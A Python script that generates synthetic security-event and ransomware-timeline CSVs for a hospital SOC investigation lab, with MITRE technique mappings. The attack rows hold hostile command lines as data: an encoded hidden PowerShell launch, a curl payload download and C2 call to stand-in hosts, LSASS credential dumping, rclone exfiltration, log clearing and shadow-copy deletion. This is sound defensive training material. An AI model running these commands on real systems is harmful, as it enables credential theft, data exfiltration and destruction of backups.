"""Generate SYNTHETIC data for Project 1 (St. Aurelia General Hospital SOC lab).

Creates:
  security_events_sample.csv        - Windows-style security events (same columns as KQL Q20 export)
  ransomware_timeline_synthetic.csv - a full ransomware attack story for the investigation exercise

All names, IPs (RFC 5737 documentation ranges / private ranges) and hashes are fictional.
Usage: python generate_p1_data.py
"""
import csv
import hashlib
import random
from datetime import datetime, timedelta
from pathlib import Path

random.seed(7)
OUT = Path(__file__).parent
START = datetime(2026, 12, 1, 6, 0, 0)

HOSTS = ["NURSE-WS01", "NURSE-WS02", "RADIOLOGY-WS01", "EHR-SRV01", "PACS-SRV01", "LIS-SRV01", "BILLING-SRV01"]
USERS = ["dr.patel", "nurse.jones", "nurse.kim", "lab.tech01", "billing.officer", "it.admin", "svc.backup"]
COLS = ["TimeGenerated", "Computer", "Account", "EventID", "Activity", "IpAddress",
        "NewProcessName", "CommandLine", "ObjectName"]


def ts(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def row(t, host, user, eid, activity, ip="-", proc="", cmd="", obj=""):
    return {"TimeGenerated": ts(t), "Computer": host, "Account": f"STAURELIA\\{user}", "EventID": eid,
            "Activity": activity, "IpAddress": ip, "NewProcessName": proc, "CommandLine": cmd, "ObjectName": obj}


def security_events():
    rows = []
    t = START
    # --- normal hospital activity ---
    for _ in range(220):
        t += timedelta(minutes=random.randint(1, 6))
        host, user = random.choice(HOSTS), random.choice(USERS)
        kind = random.random()
        if kind < 0.45:
            rows.append(row(t, host, user, 4624, "4624 - An account was successfully logged on",
                            f"10.20.{random.randint(1, 4)}.{random.randint(10, 200)}"))
        elif kind < 0.75:
            proc = random.choice([r"C:\Program Files\StAureliaEHR\ehr_client.exe",
                                  r"C:\Program Files\PACSViewer\pacs_viewer.exe",
                                  r"C:\Windows\System32\svchost.exe",
                                  r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"])
            rows.append(row(t, host, user, 4688, "4688 - A new process has been created", proc=proc, cmd=f'"{proc}"'))
        elif kind < 0.85:
            rows.append(row(t, host, user, 4625, "4625 - An account failed to log on",
                            f"10.20.{random.randint(1, 4)}.{random.randint(10, 200)}"))
        else:
            rows.append(row(t, "EHR-SRV01", "svc.backup", 4688, "4688 - A new process has been created",
                            proc=r"C:\Program Files\Backup\backup_agent.exe",
                            cmd=r'backup_agent.exe --target \\backup01\ehr --verify'))

    # --- attack chain on NURSE-WS01 ---
    a = START + timedelta(hours=8)
    for i in range(12):
        rows.append(row(a + timedelta(seconds=20 * i), "NURSE-WS01", "nurse.jones", 4625,
                        "4625 - An account failed to log on", "203.0.113.45"))
    a += timedelta(minutes=5)
    rows.append(row(a, "NURSE-WS01", "nurse.jones", 4624, "4624 - An account was successfully logged on", "203.0.113.45"))
    enc = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
    a += timedelta(minutes=2)
    rows.append(row(a, "NURSE-WS01", "nurse.jones", 4688, "4688 - A new process has been created",
                    proc=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    cmd=f"powershell.exe -nop -w hidden -enc {enc}"))
    a += timedelta(minutes=1)
    rows.append(row(a, "NURSE-WS01", "nurse.jones", 4688, "4688 - A new process has been created",
                    proc=r"C:\Windows\System32\curl.exe",
                    cmd="curl.exe -o C:\\Users\\Public\\upd.exe http://update-ehr-portal.example/upd.exe"))
    for tool in ["whoami.exe", "net.exe", "ipconfig.exe", "systeminfo.exe", "nltest.exe"]:
        a += timedelta(seconds=30)
        rows.append(row(a, "NURSE-WS01", "nurse.jones", 4688, "4688 - A new process has been created",
                        proc=rf"C:\Windows\System32\{tool}", cmd=tool))
    a += timedelta(minutes=3)
    fake_hash = hashlib.sha256(b"st-aurelia-lab-fake-payload").hexdigest()
    rows.append(row(a, "NURSE-WS01", "nurse.jones", 4688, "4688 - A new process has been created",
                    proc=r"C:\Users\Public\upd.exe", cmd=f"upd.exe --sha256 {fake_hash} --c2 198.51.100.23:443"))
    a += timedelta(minutes=2)
    rows.append(row(a, "NURSE-WS01", "nurse.jones", 4720, "4720 - A user account was created"))
    rows.append(row(a + timedelta(seconds=5), "NURSE-WS01", "nurse.jones", 4732,
                    "4732 - A member was added to a security-enabled local group"))
    rows.append(row(a + timedelta(minutes=1), "NURSE-WS01", "nurse.jones", 4698, "4698 - A scheduled task was created"))
    rows.append(row(a + timedelta(minutes=4), "EHR-SRV01", "nurse.jones", 4663, "4663 - An attempt was made to access an object",
                    obj=r"C:\ClinicalShare\Patient_Records_Export.csv"))
    for i in range(30):
        rows.append(row(a + timedelta(minutes=6, seconds=3 * i), "PACS-SRV01", "nurse.jones", 4663,
                        "4663 - An attempt was made to access an object",
                        obj=rf"D:\PACS\Studies\study_{i:04d}.dcm.locked"))
    rows.append(row(a + timedelta(minutes=8), "NURSE-WS01", "nurse.jones", 4719, "4719 - System audit policy was changed"))
    rows.sort(key=lambda r: r["TimeGenerated"])
    with open(OUT / "security_events_sample.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=COLS)
        w.writeheader()
        w.writerows(rows)
    return len(rows)


def ransomware_timeline():
    t0 = datetime(2026, 11, 18, 7, 42, 0)
    steps = [
        # minutes, host, user, event, process, command/detail, description, tactic, technique
        (0, "NURSE-WS02", "nurse.kim", "Email", "OUTLOOK.EXE", "From: hr-roster@staurelia-payroll.example Subject: Updated ward roster", "Phishing email with macro document delivered", "Initial Access", "T1566.001"),
        (6, "NURSE-WS02", "nurse.kim", "4688", "WINWORD.EXE", "WINWORD.EXE Ward_Roster_Dec.docm", "User opens the attachment and enables macros", "Execution", "T1204.002"),
        (7, "NURSE-WS02", "nurse.kim", "4688", "powershell.exe", "powershell -nop -w hidden -enc <base64>", "Macro launches hidden encoded PowerShell", "Execution", "T1059.001"),
        (8, "NURSE-WS02", "nurse.kim", "DNS", "powershell.exe", "query cdn-staurelia-update.example -> 198.51.100.23", "Payload downloaded from attacker server", "Command and Control", "T1105"),
        (10, "NURSE-WS02", "nurse.kim", "4698", "schtasks.exe", "schtasks /create /tn WardSync /tr C:\\Users\\Public\\wsync.exe /sc onlogon", "Persistence through scheduled task", "Persistence", "T1053.005"),
        (15, "NURSE-WS02", "nurse.kim", "4688", "rundll32.exe", "rundll32 comsvcs.dll MiniDump <lsass pid>", "Credential dumping from LSASS memory", "Credential Access", "T1003.001"),
        (22, "NURSE-WS02", "nurse.kim", "4688", "net.exe", "net group \"Domain Admins\" /domain", "Enumeration of privileged groups", "Discovery", "T1069.002"),
        (24, "NURSE-WS02", "nurse.kim", "4688", "nltest.exe", "nltest /dclist:staurelia.local", "Domain controller discovery", "Discovery", "T1018"),
        (31, "NURSE-WS02", "nurse.kim", "4688", "adfind.exe", "adfind -f objectcategory=computer", "Hospital server enumeration (EHR, PACS, LIS)", "Discovery", "T1087.002"),
        (55, "EHR-SRV01", "it.admin", "4624", "-", "LogonType 10 from 10.20.3.57 (NURSE-WS02)", "RDP to EHR server with stolen admin credentials", "Lateral Movement", "T1021.001"),
        (58, "EHR-SRV01", "it.admin", "4688", "cmd.exe", "net share", "Share discovery on EHR server", "Discovery", "T1135"),
        (64, "PACS-SRV01", "it.admin", "4624", "-", "LogonType 3 from 10.20.1.15 (EHR-SRV01)", "SMB logon to PACS imaging server", "Lateral Movement", "T1021.002"),
        (70, "PACS-SRV01", "it.admin", "4688", "rclone.exe", "rclone copy D:\\PACS\\Studies remote:exfil --max-age 30d", "Imaging studies exfiltrated before encryption", "Exfiltration", "T1567.002"),
        (95, "PACS-SRV01", "it.admin", "4719", "auditpol.exe", "auditpol /clear /y", "Audit policy cleared to hide activity", "Defense Evasion", "T1562.002"),
        (97, "PACS-SRV01", "it.admin", "1102", "wevtutil.exe", "wevtutil cl Security", "Security log cleared", "Defense Evasion", "T1070.001"),
        (99, "PACS-SRV01", "it.admin", "4688", "vssadmin.exe", "vssadmin delete shadows /all /quiet", "Shadow copies deleted to prevent recovery", "Impact", "T1490"),
        (100, "EHR-SRV01", "it.admin", "4688", "vssadmin.exe", "vssadmin delete shadows /all /quiet", "Shadow copies deleted on EHR server", "Impact", "T1490"),
        (102, "BACKUP01", "it.admin", "4688", "net.exe", "net stop \"Backup Agent\" /y", "Backup service stopped", "Impact", "T1489"),
        (105, "PACS-SRV01", "it.admin", "4688", "locker.exe", "locker.exe --path D:\\PACS --ext .stalock", "Encryption of PACS image store begins", "Impact", "T1486"),
        (106, "PACS-SRV01", "it.admin", "4663", "locker.exe", "D:\\PACS\\Studies\\*.dcm -> *.dcm.stalock (2,400 files/min)", "Mass file modification", "Impact", "T1486"),
        (108, "EHR-SRV01", "it.admin", "4688", "locker.exe", "locker.exe --path E:\\EHRData --ext .stalock", "Encryption of EHR data volume", "Impact", "T1486"),
        (110, "PACS-SRV01", "it.admin", "File", "locker.exe", "README_STALOCK.txt created in every folder", "Ransom note dropped", "Impact", "T1486"),
        (118, "RADIOLOGY-WS01", "dr.patel", "Helpdesk", "-", "Ticket: cannot open CT images for trauma patient", "Clinical impact: radiology cannot load images", "Impact", "T1486"),
        (125, "EHR-SRV01", "-", "Monitoring", "-", "EHR application health check failed", "Clinical impact: EHR unavailable, wards switch to paper", "Impact", "T1486"),
    ]
    with open(OUT / "ransomware_timeline_synthetic.csv", "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["Timestamp", "Host", "User", "EventID_or_Source", "Process", "Detail", "Description", "MITRE_Tactic", "MITRE_Technique"])
        for m, *rest in steps:
            w.writerow([ts(t0 + timedelta(minutes=m))] + rest)
    return len(steps)


if __name__ == "__main__":
    print("security_events_sample.csv rows:", security_events())
    print("ransomware_timeline_synthetic.csv rows:", ransomware_timeline())
